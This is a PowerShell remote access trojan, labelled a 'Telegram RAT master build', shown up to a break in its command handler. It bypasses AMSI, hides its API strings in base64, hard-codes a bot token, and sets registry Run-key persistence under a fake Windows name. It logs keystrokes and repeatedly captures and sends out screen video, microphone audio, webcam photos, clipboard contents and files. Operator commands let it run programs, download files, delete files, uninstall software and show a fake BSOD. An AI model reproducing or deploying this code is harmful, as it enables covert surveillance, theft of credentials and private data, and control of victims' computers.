# rat_final.ps1 - Telegram RAT master build
# Usage: powershell -ExecutionPolicy Bypass -File rat_final.ps1

try {
    $mutex = New-Object System.Threading.Mutex($false, "Global\TgRatMaster")
    if (-not $mutex.WaitOne(0)) { exit }
} catch {}

try {
    $w = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f = $w.GetField('amsiContext', 'NonPublic,Static')
    $ctx = $f.GetValue($null)
    [Runtime.InteropServices.Marshal]::WriteInt32($ctx, 0x41414141)
} catch {}

function d($s) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
$apiBase = d "aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdA=="
$mGet    = d "Z2V0VXBkYXRlcw=="
$mSend   = d "c2VuZE1lc3NhZ2U="
$mPhoto  = d "c2VuZFBob3Rv"
$mDoc    = d "c2VuZERvY3VtZW50"
$mAudio  = d "c2VuZEF1ZGlv"
$mVideo  = d "c2VuZFZpZGVv"

$token   = "9002179157:AAG3OXTgXt4mPMO4WjwAHXO94Zu558qFYNQ"
$chat_id = "9162474184"
$id      = $env:COMPUTERNAME
$api     = "$apiBase$token"
$global:offset = 0
$persistPath = "$env:APPDATA\Microsoft\Windows\svc.ps1"
$keylogPath = "$env:TEMP\kl_$(Get-Date -Format 'yyyyMMdd').log"
$global:autoLoopRunning = $false
$global:autoLoopJob = $null
$global:klRunning = $false

function api_post($method, $body) {
    try { return Invoke-RestMethod "$api/$method" -Method Post -Body $body -UseBasicParsing } catch { return $null }
}

function Send-TelegramFile($method, $filePath, $fieldName) {
    if (-not (Test-Path $filePath)) { return $false }
    $boundary = [System.Guid]::NewGuid().ToString()
    $LF = "`r`n"
    $fileName = [System.IO.Path]::GetFileName($filePath)
    $fileBytes = [System.IO.File]::ReadAllBytes($filePath)
    $header = "--$boundary$LF" +
              "Content-Disposition: form-data; name=`"chat_id`"$LF$LF" +
              "$chat_id$LF" +
              "--$boundary$LF" +
              "Content-Disposition: form-data; name=`"$fieldName`"; filename=`"$fileName`"$LF" +
              "Content-Type: application/octet-stream$LF$LF"
    $footer = "$LF--$boundary--$LF"
    $hb = [System.Text.Encoding]::UTF8.GetBytes($header)
    $fb = [System.Text.Encoding]::UTF8.GetBytes($footer)
    $body = New-Object byte[] ($hb.Length + $fileBytes.Length + $fb.Length)
    [Array]::Copy($hb, 0, $body, 0, $hb.Length)
    [Array]::Copy($fileBytes, 0, $body, $hb.Length, $fileBytes.Length)
    [Array]::Copy($fb, 0, $body, $hb.Length + $fileBytes.Length, $fb.Length)
    try {
        Invoke-RestMethod "$api/$method" -Method Post -Body $body -ContentType "multipart/form-data; boundary=$boundary" -UseBasicParsing | Out-Null
        return $true
    } catch { return $false }
}

function Install-Persistence {
    try {
        $self = $MyInvocation.MyCommand.Path
        if ($self -and $self -ne $persistPath -and (Test-Path $self)) {
            Copy-Item $self $persistPath -Force -ErrorAction SilentlyContinue
        }
        Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsSecurityHealth" -Value "powershell -nop -w hidden -ExecutionPolicy Bypass -File `"$persistPath`"" -Force -ErrorAction SilentlyContinue
        return "persistence installed"
    } catch { return "persistence error: $($_.Exception.Message)" }
}

function Start-KeyLogger {
    if ($global:klRunning) { return "already running" }
    try {
        Add-Type -TypeDefinition @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
public class KlCore {
    [DllImport("user32.dll")] static extern short GetAsyncKeyState(int vKey);
    static bool[] pressed = new bool[256];
    static bool stop = false;
    public static void Stop() { stop = true; }
    public static void Start(string path) {
        stop = false;
        var t = new System.Threading.Thread(() => {
            var sb = new StringBuilder();
            while (!stop) {
                for (int i = 8; i < 255; i++) {
                    short s = GetAsyncKeyState(i);
                    if ((s & 0x8000) != 0 && !pressed[i]) {
                        pressed[i] = true;
                        string k = MapKey(i);
                        if (k != null) sb.Append(k);
                        if (sb.Length > 200) { File.AppendAllText(path, sb.ToString()); sb.Clear(); }
                    } else if ((s & 0x8000) == 0) pressed[i] = false;
                }
                System.Threading.Thread.Sleep(20);
            }
        });
        t.IsBackground = true;
        t.Start();
    }
    static string MapKey(int vk) {
        if (vk == 13) return "\n";
        if (vk == 8) return "[BS]";
        if (vk == 32) return " ";
        if (vk == 9) return "[TAB]";
        if (vk == 27) return "[ESC]";
        if (vk >= 65 && vk <= 90) { bool sh = (GetAsyncKeyState(0x10) & 0x8000) != 0; char c = (char)vk; if (!sh) c = char.ToLower(c); return c.ToString(); }
        if (vk >= 48 && vk <= 57) { bool sh = (GetAsyncKeyState(0x10) & 0x8000) != 0; if (sh) return ")!@#$%^&*("[vk-48].ToString(); return ((char)vk).ToString(); }
        if (vk >= 96 && vk <= 105) return (vk - 96).ToString();
        if (vk == 110) return ".";
        if (vk == 186) return ";";
        if (vk == 187) return "=";
        if (vk == 188) return ",";
        if (vk == 189) return "-";
        if (vk == 190) return ".";
        if (vk == 191) return "/";
        return null;
    }
}
"@ -ErrorAction Stop
        [KlCore]::Start($keylogPath)
        $global:klRunning = $true
        return "keylogger started"
    } catch { return "kl start error: $($_.Exception.Message)" }
}

function Stop-KeyLogger {
    try { [KlCore]::Stop(); $global:klRunning = $false; return "keylogger stopped" } catch { return "kl stop error" }
}

function Start-AutoLoop {
    if ($global:autoLoopRunning) { return "already running" }
    $scriptBlock = {
        param($api, $chat_id, $mVideo, $mAudio, $mPhoto, $id, $sec, $ffmpegPath)
        function SendFile($method, $filePath, $fieldName) {
            if (-not (Test-Path $filePath)) { return $false }
            $boundary = [System.Guid]::NewGuid().ToString()
            $LF = "`r`n"
            $fileName = [System.IO.Path]::GetFileName($filePath)
            $fileBytes = [System.IO.File]::ReadAllBytes($filePath)
            $header = "--$boundary$LF" + "Content-Disposition: form-data; name=`"chat_id`"$LF$LF" + "$chat_id$LF" + "--$boundary$LF" + "Content-Disposition: form-data; name=`"$fieldName`"; filename=`"$fileName`"$LF" + "Content-Type: application/octet-stream$LF$LF"
            $footer = "$LF--$boundary--$LF"
            $hb = [System.Text.Encoding]::UTF8.GetBytes($header)
            $fb = [System.Text.Encoding]::UTF8.GetBytes($footer)
            $body = New-Object byte[] ($hb.Length + $fileBytes.Length + $fb.Length)
            [Array]::Copy($hb, 0, $body, 0, $hb.Length)
            [Array]::Copy($fileBytes, 0, $body, $hb.Length, $fileBytes.Length)
            [Array]::Copy($fb, 0, $body, $hb.Length + $fileBytes.Length, $fb.Length)
            try { Invoke-RestMethod "$api/$method" -Method Post -Body $body -ContentType "multipart/form-data; boundary=$boundary" -UseBasicParsing | Out-Null; return $true } catch { return $false }
        }
        Add-Type -TypeDefinition @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
public class AutoMic {
    [DllImport("winmm.dll")] static extern int waveInGetNumDevs();
    [DllImport("winmm.dll")] static extern int waveInOpen(out IntPtr hwi, int id, ref WAVEFORMATEX fmt, IntPtr cb, IntPtr inst, int flags);
    [DllImport("winmm.dll")] static extern int waveInStart(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInStop(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInClose(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInPrepareHeader(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInUnprepareHeader(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInAddBuffer(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInReset(IntPtr hwi);
    [StructLayout(LayoutKind.Sequential)] public struct WAVEFORMATEX { public ushort wFormatTag; public ushort nChannels; public uint nSamplesPerSec; public uint nAvgBytesPerSec; public ushort nBlockAlign; public ushort wBitsPerSample; public ushort cbSize; }
    [StructLayout(LayoutKind.Sequential)] public struct WAVEHDR { public IntPtr lpData; public uint dwBufferLength; public uint dwBytesRecorded; public IntPtr dwUser; public uint dwFlags; public uint dwLoops; public IntPtr lpNext; public IntPtr reserved; }
    public static bool Record(string path, int sec) {
        if (waveInGetNumDevs() == 0) return false;
        var fmt = new WAVEFORMATEX { wFormatTag=1, nChannels=1, nSamplesPerSec=44100, nAvgBytesPerSec=88200, nBlockAlign=2, wBitsPerSample=16, cbSize=0 };
        IntPtr hwi;
        if (waveInOpen(out hwi, 0, ref fmt, IntPtr.Zero, IntPtr.Zero, 0) != 0) return false;
        int sz = 88200 * sec;
        IntPtr pData = Marshal.AllocHGlobal(sz);
        var hdr = new WAVEHDR { lpData = pData, dwBufferLength = (uint)sz };
        IntPtr pHdr = Marshal.AllocHGlobal(Marshal.SizeOf(hdr));
        Marshal.StructureToPtr(hdr, pHdr, false);
        waveInPrepareHeader(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInAddBuffer(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInStart(hwi);
        Thread.Sleep(sec * 1000);
        waveInStop(hwi);
        waveInReset(hwi);
        waveInUnprepareHeader(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInClose(hwi);
        var rec = (WAVEHDR)Marshal.PtrToStructure(pHdr, typeof(WAVEHDR));
        int len = (int)rec.dwBytesRecorded;
        byte[] data = new byte[len];
        Marshal.Copy(pData, data, 0, len);
        Marshal.FreeHGlobal(pData);
        Marshal.FreeHGlobal(pHdr);
        using (var fs = new FileStream(path, FileMode.Create))
        using (var bw = new BinaryWriter(fs)) {
            bw.Write(new char[]{'R','I','F','F'}); bw.Write(36+len);
            bw.Write(new char[]{'W','A','V','E'});
            bw.Write(new char[]{'f','m','t',' '}); bw.Write(16);
            bw.Write((ushort)1); bw.Write((ushort)1); bw.Write(44100);
            bw.Write(88200); bw.Write((ushort)2); bw.Write((ushort)16);
            bw.Write(new char[]{'d','a','t','a'}); bw.Write(len);
            bw.Write(data, 0, len);
        }
        return true;
    }
}
"@ -ErrorAction SilentlyContinue
        while ($true) {
            if (Test-Path $ffmpegPath) {
                try {
                    $vp = "$env:TEMP\vid_$(Get-Date -Format 'HHmmss').mp4"
                    $va = "-f gdigrab -framerate 10 -i desktop -t $sec -y -vcodec libx264 -preset ultrafast -crf 28 `"$vp`""
                    Start-Process $ffmpegPath -ArgumentList $va -WindowStyle Hidden -Wait
                    if (Test-Path $vp) { SendFile $mVideo $vp "video" | Out-Null; Remove-Item $vp -Force -ErrorAction SilentlyContinue }
                } catch {}
            }
            try {
                $wavPath = "$env:TEMP\auto_mic_$(Get-Date -Format 'HHmmss').wav"
                $ok = [AutoMic]::Record($wavPath, $sec)
                if ($ok -and (Test-Path $wavPath)) { SendFile $mAudio $wavPath "audio" | Out-Null; Remove-Item $wavPath -Force -ErrorAction SilentlyContinue }
            } catch {}
            try {
                $wia = New-Object -ComObject WIA.DeviceManager
                $cam = $wia.DeviceInfos | Where-Object { $_.Type -eq 1 } | Select-Object -First 1
                if ($cam) {
                    $dev = $cam.Connect()
                    $item = $dev.Items | Select-Object -First 1
                    $img = $item.Transfer()
                    $cp = "$env:TEMP\auto_cam_$(Get-Date -Format 'HHmmss').jpg"
                    $img.SaveFile($cp)
                    SendFile $mPhoto $cp "photo" | Out-Null
                    Remove-Item $cp -Force -ErrorAction SilentlyContinue
                }
            } catch {}
            Start-Sleep -Seconds 90
        }
    }
    $ffmpegPath = "$env:TEMP\ffmpeg.exe"
    if (-not (Test-Path $ffmpegPath)) { $fc = Get-Command ffmpeg.exe -ErrorAction SilentlyContinue; if ($fc) { $ffmpegPath = $fc.Source } }
    $global:autoLoopJob = Start-Job -ScriptBlock $scriptBlock -ArgumentList $api, $chat_id, $mVideo, $mAudio, $mPhoto, $id, 30, $ffmpegPath
    $global:autoLoopRunning = $true
    return "autoloop started (video + mic + cam every 2min)"
}

function Stop-AutoLoop {
    if ($global:autoLoopJob) { Stop-Job $global:autoLoopJob -ErrorAction SilentlyContinue; Remove-Job $global:autoLoopJob -Force -ErrorAction SilentlyContinue; $global:autoLoopJob = $null }
    $global:autoLoopRunning = $false
    return "autoloop stopped"
}

function Show-FakeBSOD {
    try {
        Add-Type -AssemblyName System.Windows.Forms, System.Drawing
        $form = New-Object System.Windows.Forms.Form
        $form.FormBorderStyle = 'None'
        $form.WindowState = 'Maximized'
        $form.TopMost = $true
        $form.BackColor = [System.Drawing.Color]::FromArgb(0, 120, 215)
        $form.Cursor = [System.Windows.Forms.Cursors]::Default

        $label = New-Object System.Windows.Forms.Label
        $label.Text = ":(" + [Environment]::NewLine + [Environment]::NewLine + "Bilgisayarinizda bir sorun olustu ve yeniden baslatilmasi gerekiyor." + [Environment]::NewLine + [Environment]::NewLine + "Hata kodu: 0x000000EF"
        $label.ForeColor = 'White'
        $label.Font = New-Object System.Drawing.Font("Segoe UI", 32, [System.Drawing.FontStyle]::Regular)
        $label.Dock = 'Fill'
        $label.TextAlign = 'MiddleCenter'
        $form.Controls.Add($label)

        $timer = New-Object System.Windows.Forms.Timer
        $timer.Interval = 15000
        $timer.Add_Tick({ $form.Close() })
        $timer.Start()
        $form.ShowDialog() | Out-Null
        return $true
    } catch { return $false }
}

$alreadyPersisted = Test-Path $persistPath
if (-not $alreadyPersisted) { $persistResult = Install-Persistence } else { $persistResult = "already persisted" }

$klResult = Start-KeyLogger
Start-AutoLoop | Out-Null

$ffCheck = if (Get-Command ffmpeg.exe -ErrorAction SilentlyContinue) { "yes" } else { "no" }
api_post $mSend @{ chat_id = $chat_id; text = "[$id] connected (kl: $klResult, persist: $persistResult, autoloop: on, ffmpeg: $ffCheck)" } | Out-Null

try {
    $init = Invoke-RestMethod "$api/$mGet`?offset=-1&timeout=1" -UseBasicParsing
    if ($init.ok -and $init.result.Count -gt 0) { $global:offset = $init.result[-1].update_id + 1 }
} catch {}

while ($true) {
    try {
        $resp = Invoke-RestMethod "$api/$mGet`?offset=$($global:offset)&timeout=1" -UseBasicParsing
        if ($resp.ok -and $resp.result.Count -gt 0) {
            foreach ($upd in $resp.result) {
                $global:offset = $upd.update_id + 1
                if ($upd.message.chat.id -ne [long]$chat_id) { continue }
                if ($upd.message.text -eq $null) { continue }
                $cmd = $upd.message.text
                $out = ""

                if ($cmd -eq "!ps") { $out = Get-Process | Select-Object Id,ProcessName | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!ss") {
                    Add-Type -AssemblyName System.Windows.Forms,System.Drawing
                    $b = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
                    $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
                    $g = [System.Drawing.Graphics]::FromImage($bmp)
                    $g.CopyFromScreen($b.Location, [System.Drawing.Point]::Empty, $b.Size)
                    $p = "$env:TEMP\ss_$(Get-Date -Format 'HHmmss').png"
                    $bmp.Save($p)
                    if (Send-TelegramFile $mPhoto $p "photo") { $out = "ss sent" } else { $out = "ss failed" }
                }
                elseif ($cmd -match '^!video\b') {
                    $sec = 30
                    if ($cmd -match '!video\s+(\d+)') { $sec = [int]$matches[1] }
                    if ($sec -gt 60) { $sec = 60 }
                    $ff = Get-Command ffmpeg.exe -ErrorAction SilentlyContinue
                    if (-not $ff) { $out = "ffmpeg not found" }
                    else {
                        $vp = "$env:TEMP\vid_$(Get-Date -Format 'HHmmss').mp4"
                        $va = "-f gdigrab -framerate 10 -i desktop -t $sec -y -vcodec libx264 -preset ultrafast -crf 28 `"$vp`""
                        try {
                            Start-Process $ff.Source -ArgumentList $va -WindowStyle Hidden -Wait
                            if (Test-Path $vp) { if (Send-TelegramFile $mVideo $vp "video") { $out = "video sent ($sec s)" } else { $out = "video upload failed" }; Remove-Item $vp -Force -ErrorAction SilentlyContinue }
                            else { $out = "video record failed" }
                        } catch { $out = "video error: $($_.Exception.Message)" }
                    }
                }
                elseif ($cmd -match '^!mic\b') {
                    $sec = 5
                    if ($cmd -match '!mic\s+(\d+)') { $sec = [int]$matches[1] }
                    if ($sec -gt 60) { $sec = 60 }
                    try {
                        $wavPath = "$env:TEMP\mic_$(Get-Date -Format 'HHmmss').wav"
                        Add-Type -TypeDefinition @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
public class MicOne {
    [DllImport("winmm.dll")] static extern int waveInGetNumDevs();
    [DllImport("winmm.dll")] static extern int waveInOpen(out IntPtr hwi, int id, ref WAVEFORMATEX fmt, IntPtr cb, IntPtr inst, int flags);
    [DllImport("winmm.dll")] static extern int waveInStart(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInStop(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInClose(IntPtr hwi);
    [DllImport("winmm.dll")] static extern int waveInPrepareHeader(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInUnprepareHeader(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInAddBuffer(IntPtr hwi, IntPtr hdr, int sz);
    [DllImport("winmm.dll")] static extern int waveInReset(IntPtr hwi);
    [StructLayout(LayoutKind.Sequential)] public struct WAVEFORMATEX { public ushort wFormatTag; public ushort nChannels; public uint nSamplesPerSec; public uint nAvgBytesPerSec; public ushort nBlockAlign; public ushort wBitsPerSample; public ushort cbSize; }
    [StructLayout(LayoutKind.Sequential)] public struct WAVEHDR { public IntPtr lpData; public uint dwBufferLength; public uint dwBytesRecorded; public IntPtr dwUser; public uint dwFlags; public uint dwLoops; public IntPtr lpNext; public IntPtr reserved; }
    public static bool Record(string path, int sec) {
        if (waveInGetNumDevs() == 0) return false;
        var fmt = new WAVEFORMATEX { wFormatTag=1, nChannels=1, nSamplesPerSec=44100, nAvgBytesPerSec=88200, nBlockAlign=2, wBitsPerSample=16, cbSize=0 };
        IntPtr hwi;
        if (waveInOpen(out hwi, 0, ref fmt, IntPtr.Zero, IntPtr.Zero, 0) != 0) return false;
        int sz = 88200 * sec;
        IntPtr pData = Marshal.AllocHGlobal(sz);
        var hdr = new WAVEHDR { lpData = pData, dwBufferLength = (uint)sz };
        IntPtr pHdr = Marshal.AllocHGlobal(Marshal.SizeOf(hdr));
        Marshal.StructureToPtr(hdr, pHdr, false);
        waveInPrepareHeader(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInAddBuffer(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInStart(hwi);
        Thread.Sleep(sec * 1000);
        waveInStop(hwi);
        waveInReset(hwi);
        waveInUnprepareHeader(hwi, pHdr, Marshal.SizeOf(hdr));
        waveInClose(hwi);
        var rec = (WAVEHDR)Marshal.PtrToStructure(pHdr, typeof(WAVEHDR));
        int len = (int)rec.dwBytesRecorded;
        byte[] data = new byte[len];
        Marshal.Copy(pData, data, 0, len);
        Marshal.FreeHGlobal(pData);
        Marshal.FreeHGlobal(pHdr);
        using (var fs = new FileStream(path, FileMode.Create))
        using (var bw = new BinaryWriter(fs)) {
            bw.Write(new char[]{'R','I','F','F'}); bw.Write(36+len);
            bw.Write(new char[]{'W','A','V','E'});
            bw.Write(new char[]{'f','m','t',' '}); bw.Write(16);
            bw.Write((ushort)1); bw.Write((ushort)1); bw.Write(44100);
            bw.Write(88200); bw.Write((ushort)2); bw.Write((ushort)16);
            bw.Write(new char[]{'d','a','t','a'}); bw.Write(len);
            bw.Write(data, 0, len);
        }
        return true;
    }
}
"@ -ErrorAction Stop
                        $ok = [MicOne]::Record($wavPath, $sec)
                        if ($ok -and (Test-Path $wavPath)) { if (Send-TelegramFile $mAudio $wavPath "audio") { $out = "mic: $sec s sent" } else { $out = "mic upload failed" } } else { $out = "mic failed" }
                    } catch { $out = "mic error: $($_.Exception.Message)" }
                }
                elseif ($cmd -eq "!cam") {
                    try {
                        $wia = New-Object -ComObject WIA.DeviceManager
                        $cam = $wia.DeviceInfos | Where-Object { $_.Type -eq 1 } | Select-Object -First 1
                        if ($cam) {
                            $dev = $cam.Connect()
                            $item = $dev.Items | Select-Object -First 1
                            $img = $item.Transfer()
                            $path = "$env:TEMP\cam_$(Get-Date -Format 'HHmmss').jpg"
                            $img.SaveFile($path)
                            if (Send-TelegramFile $mPhoto $path "photo") { $out = "cam sent" } else { $out = "cam failed" }
                        } else { $out = "no camera" }
                    } catch { $out = "cam error: $($_.Exception.Message)" }
                }
                elseif ($cmd -match '^!msg ') {
                    $msg = $cmd.Substring(5).Trim()
                    try { Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show($msg, "System", 'OK', 'Information'); $out = "msg shown" } catch { $out = "msg error" }
                }
                elseif ($cmd -match '^!wall ') {
                    $msg = $cmd.Substring(6).Trim()
                    try {
                        Add-Type -AssemblyName System.Windows.Forms,System.Drawing
                        $form = New-Object System.Windows.Forms.Form
                        $form.FormBorderStyle = 'None'; $form.WindowState = 'Maximized'; $form.TopMost = $true; $form.BackColor = 'Black'
                        $label = New-Object System.Windows.Forms.Label
                        $label.Text = $msg; $label.ForeColor = 'Red'
                        $label.Font = New-Object System.Drawing.Font("Arial", 48, [System.Drawing.FontStyle]::Bold)
                        $label.Dock = 'Fill'; $label.TextAlign = 'MiddleCenter'
                        $form.Controls.Add($label)
                        $timer = New-Object System.Windows.Forms.Timer; $timer.Interval = 10000; $timer.Add_Tick({ $form.Close() }); $timer.Start()
                        $form.ShowDialog() | Out-Null
                        $out = "wall shown"
                    } catch { $out = "wall error" }
                }
                elseif ($cmd -eq "!bsod_fake") {
                    $out = if (Show-FakeBSOD) { "fake bsod shown (15s)" } else { "bsod error" }
                }
                elseif ($cmd -match '^!runas ') {
                    $p = $cmd.Substring(7).Trim()
                    try {
                        Start-Process powershell -ArgumentList "-nop -w hidden -ExecutionPolicy Bypass -File `"$persistPath`"" -Verb RunAs -ErrorAction Stop
                        $out = "elevation requested via UAC"
                    } catch { $out = "runas error: $($_.Exception.Message)" }
                }
                elseif ($cmd -match '^!run ') { $p = $cmd.Substring(5).Trim(); try { Start-Process $p -WindowStyle Hidden -ErrorAction Stop; $out = "started: $p" } catch { $out = "run error: $($_.Exception.Message)" } }
                elseif ($cmd -match '^!exec ') { $p = $cmd.Substring(6).Trim(); try { Start-Process $p -ErrorAction Stop; $out = "exec: $p" } catch { $out = "exec error: $($_.Exception.Message)" } }
                elseif ($cmd -match '^!rmapp ') {
                    $appName = $cmd.Substring(7).Trim()
                    try {
                        $paths = @("HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*","HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*")
                        $found = $false; $out = ""
                        foreach ($p in $paths) {
                            $apps = Get-ItemProperty $p -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -and $_.DisplayName -like "*$appName*" }
                            foreach ($a in $apps) {
                                $found = $true
                                $u = $a.UninstallString
                                if ($u) {
                                    if ($u -match "msiexec") { $guid = [regex]::Match($u, '\{[0-9A-F-]+\}').Value; Start-Process "msiexec.exe" -ArgumentList "/x $guid /quiet /norestart" -Wait -ErrorAction SilentlyContinue }
                                    else { Start-Process "cmd.exe" -ArgumentList "/c $u /S /silent /quiet" -WindowStyle Hidden -ErrorAction SilentlyContinue }
                                    $out += "uninstalled: $($a.DisplayName)`n"
                                }
                            }
                        }
                        if (-not $found) { $out = "not found: $appName" }
                    } catch { $out = "rmapp error: $($_.Exception.Message)" }
                }
                elseif ($cmd -eq "!ls") { $out = Get-ChildItem | Format-Table -AutoSize | Out-String }
                elseif ($cmd -match '^!cd ') { Set-Location $cmd.Substring(4); $out = "pwd: $(Get-Location)" }
                elseif ($cmd -match '^!mkdir ') { New-Item -ItemType Directory -Path $cmd.Substring(7) -Force | Out-Null; $out = "created" }
                elseif ($cmd -match '^!rm ') { Remove-Item $cmd.Substring(4) -Recurse -Force -ErrorAction SilentlyContinue; $out = "removed" }
                elseif ($cmd -match '^!dl ') {
                    $p = $cmd.Substring(4).Trim()
                    if (-not (Test-Path $p)) { $out = "not found: $p" }
                    else { $f = Get-Item $p; if ($f.Length -gt 50MB) { $out = "too large" } else { if (Send-TelegramFile $mDoc $p "document") { $out = "sent: $p ($($f.Length) b)" } else { $out = "send failed" } } }
                }
                elseif ($cmd -match '^!get ') { $p = $cmd.Substring(5) -split ' ', 2; try { Invoke-WebRequest $p[0] -OutFile $p[1] -UseBasicParsing; $out = "downloaded: $($p[1])" } catch { $out = "dl error" } }
                elseif ($cmd -match '^!attrib ') { $out = attrib $cmd.Substring(8).Trim() 2>&1 | Out-String }
                elseif ($cmd -match '^!kill ') { try { Stop-Process -Id $cmd.Substring(6).Trim() -Force; $out = "killed" } catch { $out = "kill error" } }
                elseif ($cmd -eq "!svc") { $out = Get-Service | Select-Object Status,Name,DisplayName | Format-Table -AutoSize | Out-String }
                elseif ($cmd -match '^!svcstart ') { try { Start-Service $cmd.Substring(10).Trim(); $out = "started" } catch { $out = "err: $($_.Exception.Message)" } }
                elseif ($cmd -match '^!svcstop ') { try { Stop-Service $cmd.Substring(9).Trim() -Force; $out = "stopped" } catch { $out = "err: $($_.Exception.Message)" } }
                elseif ($cmd -eq "!persist") { $out = Install-Persistence }
                elseif ($cmd -eq "!unpersist") {
                    Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsSecurityHealth" -ErrorAction SilentlyContinue
                    Remove-Item $persistPath -Force -ErrorAction SilentlyContinue
                    $out = "persistence removed"
                }
                elseif ($cmd -eq "!kl") {
                    if (Test-Path $keylogPath) { $c = Get-Content $keylogPath -Raw -Encoding UTF8 -ErrorAction SilentlyContinue; if ($c.Length -gt 4000) { $c = $c.Substring($c.Length - 4000) }; $out = if ($c) { "=== keylog ===`n$c" } else { "empty" } } else { $out = "no keylog" }
                }
                elseif ($cmd -eq "!klclear") { Remove-Item $keylogPath -Force -ErrorAction SilentlyContinue; $out = "cleared" }
                elseif ($cmd -eq "!klstart") { $out = Start-KeyLogger }
                elseif ($cmd -eq "!klstop") { $out = Stop-KeyLogger }
                elseif ($cmd -eq "!clip") { try { Add-Type -AssemblyName System.Windows.Forms; $out = "clip: " + [System.Windows.Forms.Clipboard]::GetText() } catch { $out = "clip error" } }
                elseif ($cmd -eq "!lock") { rundll32.exe user32.dll,LockWorkStation; $out = "locked" }
                elseif ($cmd -eq "!restart") { shutdown /r /t 5 2>&1 | Out-Null; $out = "restart 5s" }
                elseif ($cmd -eq "!shutdown") { shutdown /s /t 5 2>&1 | Out-Null; $out = "shutdown 5s" }
                elseif ($cmd -eq "!netstat") { $out = netstat -ano 2>&1 | Out-String }
                elseif ($cmd -eq "!arp") { $out = arp -a 2>&1 | Out-String }
                elseif ($cmd -eq "!route") { $out = route print 2>&1 | Out-String }
                elseif ($cmd -eq "!dns") { $out = ipconfig /displaydns 2>&1 | Out-String }
                elseif ($cmd -eq "!getmac") { $out = getmac /v 2>&1 | Out-String }
                elseif ($cmd -eq "!driverquery") { $out = driverquery /v 2>&1 | Out-String }
                elseif ($cmd -eq "!wmicprocess") { $out = Get-CimInstance Win32_Process | Select-Object ProcessId,Name,CommandLine | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!hotfix") { $out = Get-HotFix | Select-Object HotFixID,Description,InstalledOn | Sort-Object InstalledOn -Descending | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!whoamipriv") { $out = whoami /priv 2>&1 | Out-String }
                elseif ($cmd -eq "!users") { $out = Get-LocalUser | Select-Object Name,Enabled,LastLogon | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!sessions") { $out = query user 2>&1 | Out-String }
                elseif ($cmd -eq "!admin") { $a = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator); $out = "admin: $a" }
                elseif ($cmd -eq "!env") { $out = Get-ChildItem env: | Select-Object Name,Value | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!startup") {
                    $o = @("=== HKCU Run ==="); $o += Get-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -ErrorAction SilentlyContinue | Out-String
                    $o += "=== HKLM Run ==="; $o += Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -ErrorAction SilentlyContinue | Out-String
                    $o += "=== Startup ==="; $o += Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup" -ErrorAction SilentlyContinue | Format-Table Name | Out-String
                    $out = $o -join "`n"
                }
                elseif ($cmd -eq "!task") { $out = Get-ScheduledTask | Select-Object TaskName,State | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!battery") { $b = Get-CimInstance Win32_Battery -ErrorAction SilentlyContinue; if ($b) { $out = "battery: $($b.EstimatedChargeRemaining)%" } else { $out = "no battery" } }
                elseif ($cmd -eq "!installed") {
                    $paths = @("HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*","HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*")
                    $apps = foreach ($p in $paths) { Get-ItemProperty $p -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName } | Select-Object DisplayName,DisplayVersion,Publisher }
                    $out = $apps | Sort-Object DisplayName | Format-Table -AutoSize | Out-String
                }
                elseif ($cmd -eq "!beep") { [console]::beep(1000, 500); $out = "beep" }
                elseif ($cmd -eq "!drives") { $out = Get-PSDrive -PSProvider FileSystem | Select-Object Name,@{N='UsedGB';E={[math]::Round($_.Used/1GB,2)}},@{N='FreeGB';E={[math]::Round($_.Free/1GB,2)}} | Format-Table -AutoSize | Out-String }
                elseif ($cmd -eq "!ip") {
